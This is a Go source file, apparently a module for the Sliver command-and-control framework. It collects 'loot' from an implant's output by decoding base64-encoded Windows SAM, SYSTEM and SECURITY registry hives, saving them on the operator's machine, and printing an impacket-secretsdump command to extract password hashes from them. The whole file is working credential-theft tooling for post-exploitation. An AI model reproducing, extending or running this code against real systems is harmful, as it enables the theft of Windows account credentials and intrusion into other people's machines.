package privilege

import (
	"encoding/base64"
	"fmt"
	"os"
	"path/filepath"
	"strings"

	"github.com/bishopfox/sliver/client/console"
)

// saveLoot scans BOF output for --- NAME --- / --- END NAME --- base64 blocks,
// decodes each one, and writes it to lootDir on the operator machine.
// Returns the number of files saved.
func saveLoot(output, lootDir string, con *console.SliverClient) int {
	lines := strings.Split(output, "\n")
	var name string
	var buf strings.Builder
	saved := 0

	for _, raw := range lines {
		line := strings.TrimRight(raw, "\r")

		if strings.HasPrefix(line, "--- ") && strings.HasSuffix(line, " ---") &&
			!strings.HasPrefix(line, "--- END ") {
			name = strings.TrimSuffix(strings.TrimPrefix(line, "--- "), " ---")
			buf.Reset()
			continue
		}

		if strings.HasPrefix(line, "--- END ") && strings.HasSuffix(line, " ---") && name != "" {
			decoded, err := base64.StdEncoding.DecodeString(buf.String())
			if err != nil {
				con.PrintWarnf("[loot] decode error for %s: %s\n", name, err)
				name = ""
				continue
			}
			if err := os.MkdirAll(lootDir, 0700); err != nil {
				con.PrintWarnf("[loot] cannot create loot dir %s: %s\n", lootDir, err)
				name = ""
				continue
			}
			outPath := filepath.Join(lootDir, lootFilename(name))
			if err := os.WriteFile(outPath, decoded, 0600); err != nil {
				con.PrintWarnf("[loot] write error %s: %s\n", outPath, err)
			} else {
				con.PrintInfof("[loot] %s → %s (%s)\n", name, outPath, humanBytes(len(decoded)))
				saved++
			}
			name = ""
			continue
		}

		if name != "" {
			buf.WriteString(strings.TrimSpace(line))
		}
	}

	if saved > 0 {
		con.PrintInfof("[loot] %d file(s) written to %s\n", saved, lootDir)
		if _, err := os.Stat(filepath.Join(lootDir, "sam.save")); err == nil {
			con.PrintInfof("[loot] impacket-secretsdump -sam %s -system %s -security %s LOCAL\n",
				filepath.Join(lootDir, "sam.save"),
				filepath.Join(lootDir, "system.save"),
				filepath.Join(lootDir, "security.save"),
			)
		}
	}

	return saved
}

func lootFilename(name string) string {
	switch strings.ToUpper(name) {
	case "SAM":
		return "sam.save"
	case "SYSTEM":
		return "system.save"
	case "SECURITY":
		return "security.save"
	default:
		return strings.ToLower(strings.ReplaceAll(name, " ", "_")) + ".loot"
	}
}

func humanBytes(n int) string {
	switch {
	case n < 1024:
		return fmt.Sprintf("%d B", n)
	case n < 1024*1024:
		return fmt.Sprintf("%.1f KB", float64(n)/1024)
	default:
		return fmt.Sprintf("%.1f MB", float64(n)/1024/1024)
	}
}
